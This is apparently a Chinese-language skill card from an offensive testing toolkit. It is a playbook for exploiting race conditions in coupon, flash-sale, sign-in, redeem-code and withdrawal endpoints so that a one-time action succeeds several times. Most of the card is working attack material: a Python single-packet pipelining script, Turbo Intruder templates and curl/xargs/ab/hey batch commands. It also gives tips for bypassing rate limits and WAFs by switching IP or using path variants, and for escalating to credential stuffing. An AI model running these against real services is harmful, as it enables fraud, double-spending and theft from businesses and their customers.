---
name: race-condition
description: >-
  券 / 库存 / 提现 / 签到 / 兑换码 / 限额接口的并发竞争工序卡。触发：接口带一次性语义（领券、抢购、
  签到、抽奖、提现申请、验证码校验、试用领取）却没有任何幂等键；串行第二次被拒但并发能过多张；
  或你已经在用 `seq | xargs -P` 打但结果不稳定。产出：单包/多包两条可复现路径 + 「多领一单」的
  三向账面对照（成功次数 / 券张数 / 库存或余额变化）。
group: biz
chain_stage: ② 互联网资产权限·并发面
absorbed:
  - race-condition §2 Turbo Intruder / Last-Byte Sync
  - hunt-race-condition §10 HTTP/2 单包攻击 / §12 验证 / §13 陷阱
  - 单包并发：engine 复用 + gate 开闸等价写法
version: 1.0.0
---

# 并发竞争（把「只允许一次」变成「多领一单」）

## 一、触发信号

- 接口有一次性语义但请求里**没有** `idempotency_key / request_id / nonce / trade_no`：`/coupon/claim`、`/seckill/order`、`/inventory/lock`、`/withdraw/apply`、`/sign/in`、`/lottery/draw`、`/redeem`。
- 串行语义已被证明：连打两次，第二次回 `已领取 / 重复提交 / 库存不足 / 今日已签到`。
- 服务端逻辑是典型 check→use：先 `SELECT` 判断（是否领过 / 库存 > 0 / 次数 < 限额），再 `INSERT`/`UPDATE`，两步之间没有行锁或唯一索引。
- 计数型字段（`used_count / remain / stock / today_count`）在并发后**不等于**操作次数；或你用的多进程 `curl` 命中率忽高忽低——那是连接建立抖动，不是目标没有洞。

## 二、判据（成功判据只有一条：多领一单）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `race-confirmed` | 三向同时成立：① **串行基线**跑 N 次只有 1 次成功 ② **并发**跑 N 次有 K>1 次成功（响应可解析出不同业务凭据，如不同 `coupon_id`/`order_no`）③ **账面**在独立读点看到 K 份资源（券列表 K 张 / 库存减 K / 余额加 K×额），且订单流水只有 1 笔，或 1 份资源被计入多次 | N、K、串行值、三张账面 JSON 片段、复跑结果（≥3 次里成功 ≥2 次） |
| `race-unverified` | 并发回多个 200，但响应体都是同一份数据（同一个 `coupon_id`），或账面只有 1 份 | 只进台账，不进报告 |
| `race-hint` | 并发时错误码分布异常（串行永远 `已领取`，并发出现 `系统繁忙`/`超时`/`库存不足` 混合），或耗时曲线呈尖峰后塌陷 | 记码分布与耗时 |
| `false-positive` | ① 多个 200 里 `coupon_id` 全相同（幂等生效，只是重复回显）② 账面增量 == 1 ③ 并发成功其实是**不同账号/不同 IP 的合法多次**（不是同一主体超额） | 写明排除依据 |

硬门槛：**必须有三向对照**。只报「并发 30 个请求都返回 200」= 未验证；报「成功率 80%」但没有账面 = `false-positive`。

## 三、命令

### 3.1 先跑串行基线（缺这一步，后面无法归因）
```bash
for i in 1 2 3; do
  curl -s -X POST 'https://<TARGET>/api/coupon/claim' -H "Authorization: Bearer <TOKEN>" \
    -H 'Content-Type: application/json' -d '{"code":"<CODE>"}' -w ' <- %{http_code} %{time_total}s\n'
done
curl -s 'https://<TARGET>/api/coupon/mine?page=1&limit=100' -H "Authorization: Bearer <TOKEN>" | jq -c '.data|{total}'
curl -s 'https://<TARGET>/api/product/<PID>' | jq -c '.data|{stock,remain}'
curl -s 'https://<TARGET>/api/wallet' -H "Authorization: Bearer <TOKEN>" | jq -c '.data'
```
串行基线异常（3 次全成功 / 3 次全失败）说明**不是竞态问题** → 回 `order-state-machine` 查幂等缺口。

### 3.2 单包并发（一次 write 推 N 个完整请求，最可靠）
```python
# single_packet.py —— HTTP/1.1 管道化：30 个完整请求塞进一次 sendall，绕开 TLS 与建连抖动
import socket, ssl, time, re
HOST, PATH = '<TARGET_HOST>', '/api/coupon/claim'
BODY = b'{"code":"<CODE>"}'; N = 30
hdr = (f'POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\nAuthorization: Bearer <TOKEN>\r\n'
       f'Content-Type: application/json\r\nContent-Length: {len(BODY)}\r\nConnection: keep-alive\r\n\r\n').encode()
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((HOST, 443), timeout=5), server_hostname=HOST)
t0 = time.time(); s.sendall((hdr + BODY) * N)      # 一次系统调用 → 内核尽量合成最少的段
time.sleep(2.0); s.settimeout(4); buf = b''
try:
    while True:
        c = s.recv(1 << 16)
        if not c: break
        buf += c
except Exception: pass
ids = re.findall(rb'"(?:coupon_id|order_no|trade_no)"\s*:\s*"?([0-9A-Za-z_-]{3,})', buf)
print('elapsed=%.3f bytes=%d http200=%d uniq_biz_id=%d' % (time.time()-t0, len(buf), buf.count(b'HTTP/1.1 200'), len(set(ids))))
```
判据看 `uniq_biz_id`：**K > 1 才是「多领」**；全是同一个 id 就是幂等生效。

### 3.3 Turbo Intruder 两个模板（有 Burp 时用）
```python
# ① Last-Byte Sync（HTTP/1.1 单包）：同一连接 + gate 一次性开闸
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1,
                           requestsPerConnection=100, pipeline=True)   # pipeline=False 会变成串行发！
    for i in range(30): engine.queue(target.req, gate='race1')
    engine.openGate('race1')
def handleResponse(req, interesting):
    if req.status == 200: table.add(req)
```
```python
# ② HTTP/2 单包（真正同时到达）：一发 TCP 段承载 30 个 HEADERS+DATA
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1,
                           requestsPerConnection=1, pipeline=False, engine=Engine.HTTP2)
    for i in range(30): engine.queue(target.req, gate='g2')
    engine.openGate('g2')
def handleResponse(req, interesting):
    if req.status == 200: table.add(req)
```

### 3.4 `seq | xargs` 等价写法（无 Burp 时的批量路径）
```bash
# 朴素版：50 进程并行 curl。能用但不稳（每进程独立建连，抖动 10–200ms）
seq 1 50 | xargs -P 50 -I{} curl -s -o /tmp/race.{}.json -X POST 'https://<TARGET>/api/coupon/claim' \
  -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' -d '{"code":"<CODE>"}' 2>/dev/null
jq -rs '[.[] | .data.coupon_id // empty] | {unique: (unique|length), total: length}' /tmp/race.*.json
# 等价单包版（推荐）：全部走同一个已建好的连接（ab/hey 都做 keepalive 预连）
printf '{"code":"<CODE>"}' > /tmp/race.body
ab -k -c 30 -n 30 -p /tmp/race.body -T 'application/json' -H "Authorization: Bearer <TOKEN>" \
   'https://<TARGET>/api/coupon/claim' 2>/dev/null | grep -E 'Complete requests|Non-2xx'
hey -c 30 -n 30 -m POST -T 'application/json' -H "Authorization: Bearer <TOKEN>" \
   -body '{"code":"<CODE>"}' 'https://<TARGET>/api/coupon/claim' 2>/dev/null | tail -12
```
`xargs` 的价值在**多靶点批量**（一次打多个 code 或多个账号），不在精确同步；要精确同步用 §3.2 那 30 行。

### 3.5 变体与复跑（并发打不开时换这道门；命中一次不算结论）
```bash
seq 1 20 | xargs -P 20 -I{} curl -s -o /dev/null -X POST 'https://<TARGET>/api/draw/once' -H "Authorization: Bearer <TOKEN>"
curl -s 'https://<TARGET>/api/draw/log?page=1&limit=100' -H "Authorization: Bearer <TOKEN>" | jq -c '.data|{total}'
for r in 1 2 3 4 5; do python3 single_packet.py | tee /tmp/race.round.$r.log; done
grep -h uniq_biz_id /tmp/race.round.*.log | awk '{print $1}' | sort | uniq -c
```
限流/频控优先在网关层，换源 IP 或路径变体（`/API/SMS/SEND`、`//api/x`、`?x=1`）比改参数有效；提现类并发**只用 1 元、打到 3–5 笔就停**（见 §六）。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 券/权益多领 | 单位价值 × 可重复轮次 = 最大收益 | 本卡 §3.5，出结论 |
| 库存超卖（库存减 K、订单 K 笔） | 按商品价算资金影响 | `payment-integrity` |
| 提现并发多笔成功 | 立刻停手，只记录风险敞口（单笔 × 笔数） | `exfil`/报告，业务方冲正 |
| 余额并发双花 | 三向账面对照后交资金卡 | `payment-integrity` |
| 并发打不开但串行可重复 | 是幂等缺口不是竞态 | `order-state-machine` |
| 限流绕过成功（频控/短信） | 转撞库/枚举放大 | `credential-attack` |

## 五、常见假阴性（最容易判成「没有竞态」）

1. **`requestsPerConnection=100` + `pipeline=False`**：Turbo Intruder 会把请求排队串行发出，服务端看到的永远是串行流量，只有一个成功。改 `pipeline=True` 或 `Engine.HTTP2`。
2. **多进程 `curl` 当并发**：每进程独立 `connect()`+TLS 握手，30 个请求实际到达散布在 10–200ms，比服务端 check→use 窗口宽两个数量级。用 §3.2 单包，或 `ab -k`/`hey`。
3. **负载均衡把并发拆到多台后端**：每台各自加锁，看起来「并发无效」。判据：`X-Served-By` / `Set-Cookie` 是否轮换，能固定就固定到单台。
4. **WAF/Rate-limit 先把并发吃掉**：一半请求回 429/验证码，成功数被压成 1。先 `-c 5` 试水线再抬，或换路径变体绕过频控层。
5. **只打一次就下结论**：竞态命中率天然 20%–80%。打一轮拿到 1 次成功不能证明串行也能成功，打一轮 0 也不能否定；至少复跑 5 轮看 K 分布。
6. **唯一索引在但你换了参数维度**：`(user_id,coupon_id)` 唯一索引对同一 code 有效，但接口若接受数组或 `quantity`，一次请求插多条就绕过——那是批量参数，不是竞态。
7. **账面读点全在同一个缓存**：券列表/余额/库存都走同一 Redis 快照，K 看着是 3 校验时又变回 1。换读点（后台列表/对账单/重新登录后复读）。

## 六、清理与留痕

- **金额类目标先算风险敞口再打**：提现/退款并发只用最小金额（1 元/0.01），到 3–5 笔就停，写下「已产生 N 笔，合计 X 元，需业务方冲正」。
- 券/签到/试用这类无资金目标可以打满，结束时导出领取记录（`coupon_id` + 时间 + 接口）供业务方回收，同时作为证据。
- 落 `<RUN>/04-race/`：`single_packet.py`、`baseline.log`、`round.{1..5}.log`、`ledger.json`。**基线日志必须与并发日志一起交付**——没有基线，K>1 无法归因。
- 一次命中就把 payload 与 N 值写进留痕（`N=30, K=7, 复跑 5 轮命中 4 轮`）；别留定时任务，别在目标侧落文件。

## 七、与相邻卡的分工

本卡只负责「同时到达的多个相同请求是否被当成多次」。串行就能重复提交的幂等缺口交 `order-state-machine`；并发导致的资金双花证据与差额计算交 `payment-integrity`；库存/订单表整表核对交 `api-bulk-dump`；并发绕过限流后要枚举账号交 `credential-attack`。本卡不评判业务影响，只交付「N、K、账面三向」三个数。
